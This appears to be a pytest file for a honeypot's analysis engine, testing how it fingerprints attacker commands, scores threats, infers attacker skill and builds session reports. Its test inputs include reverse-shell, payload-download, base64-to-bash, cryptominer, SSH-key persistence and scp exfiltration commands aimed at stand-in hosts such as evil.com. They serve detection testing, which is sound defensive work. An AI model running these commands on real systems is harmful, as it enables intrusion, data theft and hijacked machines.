# tests/test_ai_engine.py
# Author: 4f4d
#
# Tests for ai_engine modules: classifier, profiler, report_generator.
# Profiler tests mock the Ollama HTTP call so they work offline.
# Run with: python -m pytest tests/test_ai_engine.py -v

import sys
import os
import asyncio
import json
from unittest.mock import AsyncMock, patch, MagicMock

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from ai_engine.classifier import (
    fingerprint_command,
    compute_threat_score,
    infer_skill_level,
)
from ai_engine.report_generator import generate_report


def run(coro):
    return asyncio.get_event_loop().run_until_complete(coro)


# ── classifier: fingerprint_command ──────────────────────────────────────────

class TestFingerprintCommand:
    def test_wget_identified(self):
        assert fingerprint_command("wget http://evil.com/payload.sh") == "wget_download"

    def test_curl_identified(self):
        assert fingerprint_command("curl -s http://c2.example.com/beacon") == "curl_download"

    def test_crontab_identified(self):
        assert fingerprint_command("crontab -e") == "persistence_cron"

    def test_bash_reverse_shell_identified(self):
        assert fingerprint_command("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1") in (
            "reverse_shell", "bash_reverse_shell"
        )

    def test_chmod_identified(self):
        assert fingerprint_command("chmod +x payload.sh") == "make_executable"

    def test_base64_identified(self):
        assert fingerprint_command("echo aGVsbG8= | base64 -d | bash") == "base64_decode"

    def test_nmap_identified(self):
        assert fingerprint_command("nmap -sV 10.0.1.0/24") == "nmap"

    def test_sqlmap_identified(self):
        assert fingerprint_command("sqlmap -u http://target.com/?id=1") == "sqlmap"

    def test_cryptominer_identified(self):
        assert fingerprint_command("./xmrig --pool stratum+tcp://pool.minexmr.com:4444") == "cryptominer"

    def test_unknown_command_returns_none(self):
        assert fingerprint_command("ls -la") is None

    def test_empty_string_returns_none(self):
        assert fingerprint_command("") is None

    def test_case_insensitive(self):
        result = fingerprint_command("WGET HTTP://EVIL.COM/PAYLOAD")
        assert result == "wget_download"


# ── classifier: compute_threat_score ─────────────────────────────────────────

class TestComputeThreatScore:
    def test_login_success_adds_baseline(self):
        score = compute_threat_score([], has_login_success=True)
        assert score >= 3.0

    def test_no_login_no_commands_score_is_zero(self):
        score = compute_threat_score([], has_login_success=False)
        assert score == 0.0

    def test_reverse_shell_raises_score_significantly(self):
        cmds = ["bash -i >& /dev/tcp/attacker.com/4444 0>&1"]
        score = compute_threat_score(cmds, has_login_success=True)
        assert score >= 6.0

    def test_score_capped_at_ten(self):
        cmds = [
            "bash -i >& /dev/tcp/x/4444 0>&1",
            "crontab -e",
            "wget http://evil.com/miner && chmod +x miner && ./xmrig",
            "tar czf /tmp/exfil.tar.gz /var/www/html",
            "scp /tmp/exfil.tar.gz attacker@evil.com:/tmp/",
            "echo ssh-rsa FAKEKEY >> ~/.ssh/authorized_keys",
        ]
        score = compute_threat_score(cmds, has_login_success=True)
        assert score <= 10.0

    def test_repeated_same_tool_not_double_counted(self):
        cmds = ["wget http://a.com/1", "wget http://b.com/2", "wget http://c.com/3"]
        score1 = compute_threat_score(["wget http://a.com/1"], has_login_success=False)
        score3 = compute_threat_score(cmds, has_login_success=False)
        assert score1 == score3   # same tool, should not multiply

    def test_long_session_adds_bonus(self):
        cmds_short = ["ls"] * 5
        cmds_long  = ["ls"] * 25
        score_short = compute_threat_score(cmds_short, has_login_success=True)
        score_long  = compute_threat_score(cmds_long,  has_login_success=True)
        assert score_long > score_short


# ── classifier: infer_skill_level ────────────────────────────────────────────

class TestInferSkillLevel:
    def test_low_score_is_script_kiddie(self):
        result = infer_skill_level(["ls", "whoami"], threat_score=1.5)
        assert result == "script_kiddie"

    def test_high_score_is_advanced(self):
        cmds = ["wget http://evil.com/shell", "chmod +x shell", "crontab -e", "nmap 10.0.1.0/24"]
        result = infer_skill_level(cmds, threat_score=7.0)
        assert result in ("advanced", "apt")

    def test_apt_requires_high_score_and_apt_tools(self):
        cmds = [
            "echo ssh-rsa FAKEKEY >> ~/.ssh/authorized_keys",
            "systemctl enable backdoor",
            "tar czf /tmp/out.tar /var/www",
            "scp /tmp/out.tar attacker@evil.com:/tmp/",
            "base64 -d <<< encoded | bash",
        ]
        result = infer_skill_level(cmds, threat_score=9.0)
        assert result in ("apt", "advanced")

    def test_return_value_is_valid_level(self):
        valid = {"script_kiddie", "intermediate", "advanced", "apt"}
        for score in (0.0, 2.0, 5.0, 8.0, 10.0):
            result = infer_skill_level([], threat_score=score)
            assert result in valid


# ── report_generator ─────────────────────────────────────────────────────────

class TestReportGenerator:
    def _make_events(self, session_id: str, commands: list[str]) -> list:
        """Build minimal mock event dicts that report_generator can consume."""
        from datetime import datetime, timezone, timedelta

        class MockEvent:
            def __init__(self, i, cmd=None, etype="command.input"):
                self.event_id      = f"evt-{i}"
                self.session_id    = session_id
                self.timestamp     = datetime(2026, 4, 17, 12, 0, i % 60, tzinfo=timezone.utc)
                self.src_ip        = "203.0.113.10"
                self.event_type    = etype
                self.protocol      = "ssh"
                self.severity      = "high"
                self.command       = cmd
                self.active_protocol = "dormammu"
                self.username      = "root" if etype == "login.success" else None
                self.raw           = None
                self.tool_fingerprint = None
                self.threat_score  = None
                self.attacker_skill = None

        events = [MockEvent(0, etype="login.success")]
        for i, cmd in enumerate(commands, 1):
            events.append(MockEvent(i, cmd=cmd))
        return events

    def test_report_has_required_keys(self):
        events = self._make_events("test-report-001", ["whoami", "id", "cat /etc/passwd"])

        # Mock Ollama so tests run offline
        with patch("ai_engine.profiler.profile_session", new_callable=AsyncMock) as mock_profile:
            mock_profile.return_value = {
                "skill_level": "script_kiddie",
                "goal": "reconnaissance",
                "tools": ["unknown"],
                "iocs": ["Attacker IP: 203.0.113.10"],
                "defenses": ["Block IP"],
            }
            report = run(generate_report("test-report-001", events))

        required = ["session_id", "src_ip", "started_at", "ended_at",
                    "duration_seconds", "summary", "timeline", "iocs",
                    "recommended_actions", "risk_score"]
        for key in required:
            assert key in report, f"Missing key in report: {key}"

    def test_report_session_id_matches(self):
        events = self._make_events("test-report-002", ["ls"])
        with patch("ai_engine.profiler.profile_session", new_callable=AsyncMock) as m:
            m.return_value = {"skill_level": "script_kiddie", "goal": "unknown", "tools": [], "iocs": [], "defenses": []}
            report = run(generate_report("test-report-002", events))
        assert report["session_id"] == "test-report-002"

    def test_empty_session_returns_gracefully(self):
        report = run(generate_report("empty-session", []))
        assert report["session_id"] == "empty-session"
        assert report["risk_score"] == 0.0

    def test_risk_score_in_valid_range(self):
        cmds = ["wget http://evil.com/shell", "chmod +x shell", "bash -i >& /dev/tcp/x/4444 0>&1"]
        events = self._make_events("test-score-range", cmds)
        with patch("ai_engine.profiler.profile_session", new_callable=AsyncMock) as m:
            m.return_value = {"skill_level": "intermediate", "goal": "persistence", "tools": [], "iocs": [], "defenses": []}
            report = run(generate_report("test-score-range", events))
        assert 0.0 <= report["risk_score"] <= 10.0

    def test_timeline_has_entry_per_event(self):
        cmds = ["whoami", "id", "uname -a"]
        events = self._make_events("test-timeline", cmds)
        with patch("ai_engine.profiler.profile_session", new_callable=AsyncMock) as m:
            m.return_value = {"skill_level": "script_kiddie", "goal": "unknown", "tools": [], "iocs": [], "defenses": []}
            report = run(generate_report("test-timeline", events))
        # Timeline should have at least as many entries as commands + login event
        assert len(report["timeline"]) >= len(cmds)

    def test_report_generated_even_when_ollama_fails(self):
        """Report generation must not crash if Ollama is unreachable."""
        cmds = ["whoami", "cat /etc/passwd"]
        events = self._make_events("test-fallback", cmds)
        with patch("ai_engine.profiler.profile_session", new_callable=AsyncMock) as m:
            m.side_effect = Exception("Ollama connection refused")
            report = run(generate_report("test-fallback", events))
        # Should still return a valid report using rule-based fallback
        assert report["session_id"] == "test-fallback"
        assert report["risk_score"] >= 0.0
